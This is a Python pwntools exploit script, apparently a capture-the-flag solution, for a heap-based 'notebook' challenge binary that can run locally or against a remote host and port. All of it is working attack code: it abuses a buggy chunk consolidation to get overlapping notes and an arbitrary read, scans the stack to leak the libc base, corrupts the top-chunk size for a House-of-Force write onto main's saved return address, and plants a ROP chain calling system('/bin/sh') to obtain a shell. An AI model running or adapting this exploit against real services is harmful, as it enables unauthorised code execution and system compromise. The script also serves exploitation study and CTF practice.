#!/usr/bin/env python3
from pwn import *
import os, sys, glob, time

context.arch = 'amd64'
context.log_level = os.getenv('LOG', 'info')
context.timeout = float(os.getenv('TIMEOUT', '5'))

BIN = './prob'
if len(sys.argv) >= 2 and not (len(sys.argv) == 3 and sys.argv[2].isdigit()):
    BIN = sys.argv[1]
BIN = os.path.abspath(BIN)
BIN_DIR = os.path.dirname(BIN)

def first_existing(paths):
    for x in paths:
        if x and os.path.exists(x):
            return os.path.abspath(x)
    return None

def first_glob(patterns):
    for pat in patterns:
        g = sorted(glob.glob(pat))
        if g:
            return os.path.abspath(g[0])
    return None

LIBC_FILE = first_existing([
    os.getenv('LIBC', ''),
    os.path.join(BIN_DIR, 'libc.so.6'),
    os.path.join(os.getcwd(), 'libc.so.6'),
]) or first_glob([
    os.path.join(BIN_DIR, 'libc.so*'),
    os.path.join(os.getcwd(), 'libc.so*'),
    '/mnt/data/libc.so*',
])

if not LIBC_FILE:
    log.failure('Need libc.so.6 in cwd or pass LIBC=./libc.so.6')
    sys.exit(1)

libc = ELF(LIBC_FILE, checksec=False)
LIBC_START_OFF = libc.symbols.get('__libc_start_main', 0)
elf = ELF(BIN, checksec=False) if os.path.exists(BIN) else None

def start():
    if len(sys.argv) == 3 and sys.argv[2].isdigit():
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)

p = start()
p.recvuntil(b'cmd > ')

def cmd(c):
    p.sendline(str(c).encode() if isinstance(c, int) else c)

def sla(x, y):
    p.sendlineafter(x, str(y).encode() if isinstance(y, int) else y)

def switch(i):
    cmd(0)
    sla(b'Book: ', i)
    p.recvuntil(b'cmd > ')

def write_note(slot, size, data):
    assert len(data) <= size
    cmd(1)
    sla(b'slot: ', slot)
    sla(b'size: ', size)
    p.sendafter(b'data: ', data)
    p.recvuntil(b'cmd > ')

def erase(slot):
    cmd(3)
    sla(b'slot: ', slot)
    p.recvuntil(b'cmd > ')

def read_note_maybe(slot):
    cmd(2)
    sla(b'slot: ', slot)
    # For probing: invalid pointer => write() emits 0 bytes, then cout prints "\ncmd > ".
    return p.recvuntil(b'\ncmd > ', drop=True)

def read_note_exact(slot, size):
    cmd(2)
    sla(b'slot: ', slot)
    data = p.recvn(size)
    p.recvuntil(b'\ncmd > ')
    return data

def p64x(x):
    return p64(x & 0xffffffffffffffff)

def u64x(b):
    return u64(b[:8].ljust(8, b'\x00'))

def parse_int_env(name, default):
    s = os.getenv(name)
    return int(s, 0) if s else default

# ----------------------------------------------------------------------
# Stable overlap primitive, same shape as solve_notebook_robust.py.
# A(0x30) | B(0x50) | C(0x30) | book1(0x310) | d0(0x30) | top
# Buggy consolidate gives A + 2*B + C = 0x100, user payload 0xf0.
# This controls the first 4 Note entries in book1 and is much more stable
# over socat/TCP than the old 0x550 payload.
# ----------------------------------------------------------------------
A1_USZ = 0x20
B1_USZ = 0x40
C1_USZ = 0x20
OVL1_USZ = 0xf0
BOOK1_HDR = 0xa0
BOOK1_OFF = 0xb0
CTRL_BYTES = OVL1_USZ - BOOK1_OFF
CTRL_SLOTS = CTRL_BYTES // 0x10
D0_OFF = 0x6e0
CUR_TOP_AFTER_STAGE1_OFF = 0x710

def make_overlap():
    switch(0)
    write_note(0, A1_USZ, b'A' * A1_USZ)
    write_note(1, B1_USZ, b'B' * B1_USZ)
    write_note(2, C1_USZ, b'C' * C1_USZ)

    switch(1)
    write_note(0, 0x20, b'D0' * 0x10)

    switch(0)
    erase(0)
    erase(1)
    erase(2)

    write_note(0, OVL1_USZ, b'Z')   # partial write preserves old book1 notes
    leak = read_note_maybe(0)
    if len(leak) < BOOK1_OFF + 16:
        log.failure(f'overlap leak too short: {len(leak)}')
        p.interactive()
        sys.exit(1)

    d0_ptr = u64x(leak[BOOK1_OFF + 8:BOOK1_OFF + 16])
    heap_base = d0_ptr - D0_OFF
    curr_top = heap_base + CUR_TOP_AFTER_STAGE1_OFF
    log.success(f'book1 note0 data = {hex(d0_ptr)}')
    log.success(f'Cage heap base   = {hex(heap_base)}')
    log.success(f'Cage current top = {hex(curr_top)}')
    log.info(f'controlled book1 slots = {CTRL_SLOTS}')
    return heap_base, curr_top

heap_base, curr_top = make_overlap()


def refill_stage1(book1_payload=b''):
    assert len(book1_payload) <= CTRL_BYTES
    buf = bytearray(b'P' * OVL1_USZ)
    # Preserve book1 chunk header, otherwise future allocator operations break.
    buf[BOOK1_HDR:BOOK1_HDR+8] = p64x(0x30)
    buf[BOOK1_HDR+8:BOOK1_HDR+16] = p64x(0x311)
    buf[BOOK1_OFF:BOOK1_OFF+len(book1_payload)] = book1_payload
    switch(0)
    erase(0)
    write_note(0, OVL1_USZ, bytes(buf))


def set_book1_slots(entries):
    assert len(entries) <= CTRL_SLOTS
    payload = b''.join(p64x(size) + p64x(addr) for addr, size in entries)
    refill_stage1(payload)


def batch_probe(addrs, size=1):
    """Safe-ish read for possibly unmapped addresses. Returns raw bytes per address.
    Use tiny sizes only; invalid pointer should produce b'' and keep the process alive.
    """
    assert len(addrs) <= CTRL_SLOTS
    set_book1_slots([(a, size) for a in addrs])
    switch(1)
    outs = []
    for i in range(len(addrs)):
        outs.append(read_note_maybe(i))
    return outs


def probe(addr):
    return len(batch_probe([addr], 1)[0]) > 0


def read_exact(addr, size):
    assert size > 0
    set_book1_slots([(addr, size)])
    switch(1)
    return read_note_exact(0, size)


def read_maybe(addr, size):
    return batch_probe([addr], size)[0]

# Sanity check on a known valid Cage address.
demo = read_maybe(heap_base + 0x10, 8)
log.success('arb_read sanity: ' + demo.hex())

# ----------------------------------------------------------------------
# Leak libc through the stack, not by blind-scanning the whole libc range.
# Stack is usually close to 0x7ffffffff000. We probe page starts downward,
# then dump the mapped stack pages and look for libc return addresses.
# ----------------------------------------------------------------------
STACK_HI   = parse_int_env('STACK_HI',   0x7ffffffff000)
STACK_LO   = parse_int_env('STACK_LO',   0x7ffe00000000)  # ~512 MiB below top
STACK_STEP = parse_int_env('STACK_STEP', 0x10000)         # 64 KiB coarse step

LIBC_PTR_LO = parse_int_env('LIBC_PTR_LO', 0x700000000000)
LIBC_PTR_HI = parse_int_env('LIBC_PTR_HI', 0x800000000000)

# Offsets observed for the supplied Ubuntu 24.04 libc/ld startup path.
MAIN_RET_OFFS = {
    0x2a1ca,
    0x2a280, 0x2a285, 0x2a28a,
    0x2a2f3, 0x2a33a,
}
if LIBC_START_OFF:
    # Extra nearby possibilities across small compiler/libc variations.
    s = LIBC_START_OFF
    for add in (0x80, 0x85, 0x8a, 0xf3, 0x13a):
        MAIN_RET_OFFS.add(s + add)


def find_stack_hit():
    log.info(f'scanning stack near top: [{hex(STACK_LO)}, {hex(STACK_HI)}], step={hex(STACK_STEP)}')
    cur = STACK_HI & ~0xfff
    total = max(1, ((cur - STACK_LO) // STACK_STEP) + 1)
    done = 0
    t0 = time.time()
    while cur >= STACK_LO:
        addrs = []
        for k in range(CTRL_SLOTS):
            a = cur - k * STACK_STEP
            if a < STACK_LO:
                break
            addrs.append(a & ~0xfff)
        outs = batch_probe(addrs, 1)
        for a, out in zip(addrs, outs):
            if len(out) > 0:
                log.success(f'stack mapped probe hit: {hex(a)} byte={out[:1].hex()}')
                return a & ~0xfff
        done += len(addrs)
        if done and done % (CTRL_SLOTS * 256) == 0:
            rate = done / max(0.001, time.time() - t0)
            log.info(f'stack scan progress {done}/{total} ({100*done/total:.1f}%), {rate:.1f} probes/s')
        cur -= STACK_STEP * CTRL_SLOTS
    return None


def find_stack_mapping(hit):
    # Refine down/up page-by-page from a hit. Stop at first unmapped page.
    base = hit & ~0xfff
    lo = base
    hi = base + 0x1000
    # Keep limits sane in case something weird happens.
    for _ in range(0x1000):
        a = lo - 0x1000
        if not probe(a):
            break
        lo = a
    for _ in range(0x1000):
        a = hi
        if not probe(a):
            break
        hi = a + 0x1000
    log.success(f'stack mapping approx: [{hex(lo)}, {hex(hi)}) size={hex(hi-lo)}')
    return lo, hi


def validate_libc_base(base):
    if base & 0xfff:
        return False
    if not (LIBC_PTR_LO <= base < LIBC_PTR_HI):
        return False
    hdr = read_maybe(base, 4)
    return hdr == b'\x7fELF'


def find_libc_and_saved_rip(stack_lo, stack_hi):
    pages = []
    log.info('dumping stack pages and searching libc startup return address')
    for page in range(stack_lo, stack_hi, 0x1000):
        try:
            data = read_exact(page, 0x1000)
        except EOFError:
            raise
        except Exception as e:
            log.warning(f'failed to dump stack page {hex(page)}: {e!r}')
            continue
        pages.append((page, data))

    candidates = []
    for page, data in pages:
        for off in range(0, 0x1000 - 7, 8):
            val = u64x(data[off:off+8])
            if not (LIBC_PTR_LO <= val < LIBC_PTR_HI):
                continue
            for roff in MAIN_RET_OFFS:
                base = val - roff
                if (base & 0xfff) == 0 and LIBC_PTR_LO <= base < LIBC_PTR_HI:
                    candidates.append((page + off, val, roff, base))

    log.info(f'libc-ret style stack candidates: {len(candidates)}')
    for slot, val, roff, base in candidates[:64]:
        log.info(f'  slot={hex(slot)} val={hex(val)} off={hex(roff)} base={hex(base)}')
        if validate_libc_base(base):
            log.success(f'validated libc ELF @ {hex(base)} from stack slot {hex(slot)}')
            return base, slot

    # Fallback: scan backwards from high pointers on stack and look for ELF headers.
    # This does not identify the saved RIP slot as confidently, so we only return
    # if the candidate also matches one of the known startup offsets later.
    log.warning('startup return offset not found; no safe fallback selected')
    return None, None

stack_hit = find_stack_hit()
if stack_hit is None:
    log.failure('Could not find stack in default range.')
    log.info('Try wider: STACK_LO=0x7ffc00000000 STACK_STEP=0x10000 python3 solve_notebook_remote_stack.py HOST PORT')
    p.interactive()
    sys.exit(1)

stack_lo, stack_hi = find_stack_mapping(stack_hit)
libc_base, saved_rip = find_libc_and_saved_rip(stack_lo, stack_hi)
if not libc_base:
    log.failure('Could not derive libc base/saved RIP from stack dump.')
    log.info('Try: STACK_LO=0x7ffc00000000 STACK_STEP=0x10000 or LOG=debug for candidates')
    p.interactive()
    sys.exit(1)

libc.address = libc_base
log.success(f'libc @ {hex(libc.address)}')
log.success(f'main saved RIP slot = {hex(saved_rip)}')

rop = ROP(libc)
ret = rop.find_gadget(['ret'])[0]
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
binsh = next(libc.search(b'/bin/sh\x00'))
system = libc.sym['system']
log.info(f'pop rdi={hex(pop_rdi)} ret={hex(ret)} system={hex(system)} binsh={hex(binsh)}')

# ----------------------------------------------------------------------
# Stage 2: corrupt top size with another tiny overlap, then House-of-Force
# directly to saved RIP on the stack.
# ----------------------------------------------------------------------
A2_USZ = 0x20
B2_USZ = 0x40
C2_USZ = 0x20
D2_USZ = 0x20
OVL2_USZ = 0xf0
TOP2_HDR_OFF = 0xd0
CUR_TOP_AFTER_STAGE2_OFF = CUR_TOP_AFTER_STAGE1_OFF + 0x30 + 0x50 + 0x30 + 0x30

def corrupt_top_size():
    switch(0)
    write_note(3, A2_USZ, b'a' * A2_USZ)
    write_note(4, B2_USZ, b'b' * B2_USZ)
    write_note(5, C2_USZ, b'c' * C2_USZ)
    write_note(6, D2_USZ, b'd' * D2_USZ)

    erase(3)
    erase(4)
    erase(5)

    buf = bytearray(b'T' * OVL2_USZ)
    d_hdr = TOP2_HDR_OFF - 0x30
    # D guard chunk header, so discard/consolidate logic around top remains sane.
    buf[d_hdr:d_hdr+8] = p64x(0x30)
    buf[d_hdr+8:d_hdr+16] = p64x(0x31)
    # Real top header after D.
    buf[TOP2_HDR_OFF:TOP2_HDR_OFF+8] = p64x(0x30)
    buf[TOP2_HDR_OFF+8:TOP2_HDR_OFF+16] = p64x(0xffffffffffffffff)
    write_note(3, OVL2_USZ, bytes(buf))
    new_top = heap_base + CUR_TOP_AFTER_STAGE2_OFF
    log.success(f'top size corrupted; real top header = {hex(new_top)}')
    return new_top

new_top = corrupt_top_size()

target_payload = saved_rip - 8
target_header = target_payload - 0x10
if target_header & 0xf:
    log.failure(f'unexpected unaligned target_header={hex(target_header)}')
    p.interactive()
    sys.exit(1)

delta = (target_header - new_top) & 0xffffffffffffffff
filler_user_size = delta - 0x10
log.success(f'House-of-Force target payload = {hex(target_payload)}')
log.info(f'filler user size = {hex(filler_user_size)}')

switch(0)
write_note(7, filler_user_size, b'F')

payload = flat(
    0xdeadbeefdeadbeef,
    ret,
    pop_rdi,
    binsh,
    system,
)
write_note(8, len(payload), payload)
log.success('ROP written. Exiting main to trigger system("/bin/sh")')
cmd(6)
p.interactive()
